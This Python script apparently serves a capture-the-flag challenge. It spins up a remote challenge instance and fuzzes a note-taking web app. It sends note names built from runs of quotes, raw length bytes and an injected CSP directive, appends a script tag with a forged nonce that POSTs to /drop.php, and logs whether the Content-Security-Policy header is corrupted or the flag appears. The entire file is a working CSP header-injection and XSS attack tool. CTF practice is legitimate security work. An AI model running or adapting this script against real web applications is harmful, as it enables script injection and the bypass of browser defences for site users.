#!/usr/bin/env python3
from __future__ import annotations

import collections
import importlib.util
import json
import re
import time
import urllib.parse
from pathlib import Path


ROOT = Path(__file__).resolve().parent
JSON_OUT = ROOT / "88_remote_broad_csp_oracle.json"
TEXT_OUT = ROOT / "88_remote_broad_csp_oracle.out"


def load(name: str, file: str):
    spec = importlib.util.spec_from_file_location(name, ROOT / file)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot load {file}")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


remote17 = load("remote17_for_88", "17_remote_instance_surface_probe.py")
remote85 = load("remote85_for_88", "85_remote_midspan_header_oracle.py")


def case_bytes() -> list[tuple[str, bytes]]:
    cases: list[tuple[str, bytes]] = []
    seen: set[bytes] = set()

    def add(label: str, name: bytes) -> None:
        name = name[:520]
        if name in seen:
            return
        seen.add(name)
        cases.append((label, name))

    for q in range(0, 521, 4):
        add(f"q{q:03d}", b"'" * q)
    for q in range(0, 519, 8):
        add(f"q{q:03d}_len1800", b"'" * q + (0x1800).to_bytes(2, "little"))

    directive = b"A; script-src-elem data:; x"
    short = b"COD3XSS"
    for q in range(0, 97, 4):
        add(f"q{q:03d}_directive", b"'" * q + directive)
        add(f"q{q:03d}_short", b"'" * q + short)

    # Midspan controls from the local temporal probe are cheap to re-check against
    # the live deployment and exercise non-printable zend_string-header-shaped bytes.
    try:
        control84 = load("control84_for_88", "84_midspan_nonce_header_control.py")
        for label, name in control84.cases():
            add(f"control84_{label}", name)
    except Exception as exc:
        add("control84_import_failed_marker", f"CONTROL84_IMPORT_FAILED:{type(exc).__name__}".encode())

    return cases


def normal_nonce(csp: str) -> bool:
    return bool(re.search(r"script-src 'nonce-[0-9a-f]{32}'", csp))


def interesting(case: dict) -> bool:
    if case.get("draft_failed"):
        return True
    if case.get("status") != 200:
        return True
    if not case.get("normal_nonce"):
        return True
    if case.get("csp_has_shortnonce") or case.get("csp_has_data_directive"):
        return True
    if case.get("csp_has_script_self") or case.get("multi_csp"):
        return True
    if case.get("body_has_nhnc"):
        return True
    return False


def main() -> int:
    report: dict = {"cases": []}
    rc = 0
    start_report: dict = {}
    try:
        start_report, web_url = remote85.start_remote_instance()
        report["start"] = start_report
        report["web_url"] = web_url
        if not web_url:
            rc = 1
            return rc

        root_status, root_headers, root_body = remote17.http(web_url.rstrip("/") + "/")
        report["root"] = {
            "status": root_status,
            "csp": root_headers.get("Content-Security-Policy", ""),
            "title": re.findall(r"<title>(.*?)</title>", root_body.decode("utf-8", "replace"), re.I | re.S)[:3],
        }

        carry = (
            '<script nonce="COD3XSS">'
            "fetch('/drop.php?slot=codex88',{method:'POST',body:'codex88-exec'})"
            "</script>"
        )
        cases = case_bytes()
        report["case_count_planned"] = len(cases)
        for idx, (label, name) in enumerate(cases):
            row = {"label": label, "name_len": len(name)}
            try:
                loc = remote17.create_note(web_url, name, b"", f"codex88-{idx:03d}")
                if not loc:
                    row["draft_failed"] = True
                    report["cases"].append(row)
                    continue
                url = loc + "&" + urllib.parse.urlencode({"carry": carry})
                status, headers, body = remote17.http(url)
                text = body.decode("utf-8", "replace")
                csp_values = [v for k, v in headers.items() if k.lower() == "content-security-policy"]
                csp = headers.get("Content-Security-Policy", "")
                row.update(
                    {
                        "status": status,
                        "body_len": len(body),
                        "csp": csp,
                        "normal_nonce": normal_nonce(csp),
                        "csp_nonce": (re.search(r"script-src 'nonce-([^']*)'", csp) or [None, None])[1],
                        "csp_has_shortnonce": "nonce-COD3XSS" in csp,
                        "csp_has_data_directive": "script-src-elem data:" in csp,
                        "csp_has_script_self": "script-src 'self'" in csp or "script-src self" in csp,
                        "multi_csp": len(csp_values) > 1,
                        "body_has_script": "<script" in text.lower(),
                        "body_has_nhnc": "NHNC{" in text,
                        "body_window": text[text.lower().find("<script") - 120 : text.lower().find("<script") + 260]
                        if "<script" in text.lower()
                        else "",
                    }
                )
            except Exception as exc:
                row["exception"] = {"type": type(exc).__name__, "message": str(exc)}
            report["cases"].append(row)
            time.sleep(0.03)
    except Exception as exc:
        report["exception"] = {"type": type(exc).__name__, "message": str(exc)}
        rc = 1
    finally:
        try:
            if start_report:
                remote85.delete_remote_instance(start_report)
        except Exception as exc:
            report["delete_exception"] = {"type": type(exc).__name__, "message": str(exc)}
        report["delete"] = start_report.get("delete_response") if start_report else None
        counts = collections.Counter(str(c.get("status")) for c in report.get("cases", []))
        interesting_cases = [c for c in report.get("cases", []) if interesting(c)]
        report["status_counts"] = dict(counts)
        report["interesting_count"] = len(interesting_cases)
        report["interesting"] = interesting_cases[:80]
        JSON_OUT.write_text(json.dumps(report, indent=2, sort_keys=True))

        mutated = [
            c for c in report.get("cases", [])
            if c.get("csp_has_shortnonce")
            or c.get("csp_has_data_directive")
            or c.get("csp_has_script_self")
            or (c.get("status") == 200 and not c.get("normal_nonce"))
        ]
        lines = [
            "# remote broad CSP oracle",
            f"web_url={report.get('web_url')}",
            f"pow_status={report.get('start', {}).get('pow_response', {}).get('status')}",
            f"start_status={report.get('start', {}).get('start_response', {}).get('status')}",
            f"case_count={len(report.get('cases', []))} status_counts={dict(counts)}",
            f"mutated_count={len(mutated)} interesting_count={len(interesting_cases)} exception={report.get('exception')}",
            f"delete={report.get('delete')}",
        ]
        for case in interesting_cases[:40]:
            lines.append(
                f"{case.get('label')}: status={case.get('status')} draft_failed={case.get('draft_failed')} "
                f"normal_nonce={case.get('normal_nonce')} short={case.get('csp_has_shortnonce')} "
                f"data_dir={case.get('csp_has_data_directive')} self={case.get('csp_has_script_self')} "
                f"body_script={case.get('body_has_script')} exc={case.get('exception')}"
            )
        TEXT_OUT.write_text("\n".join(lines) + "\n")
        print(TEXT_OUT.read_text())
    return rc


if __name__ == "__main__":
    raise SystemExit(main())
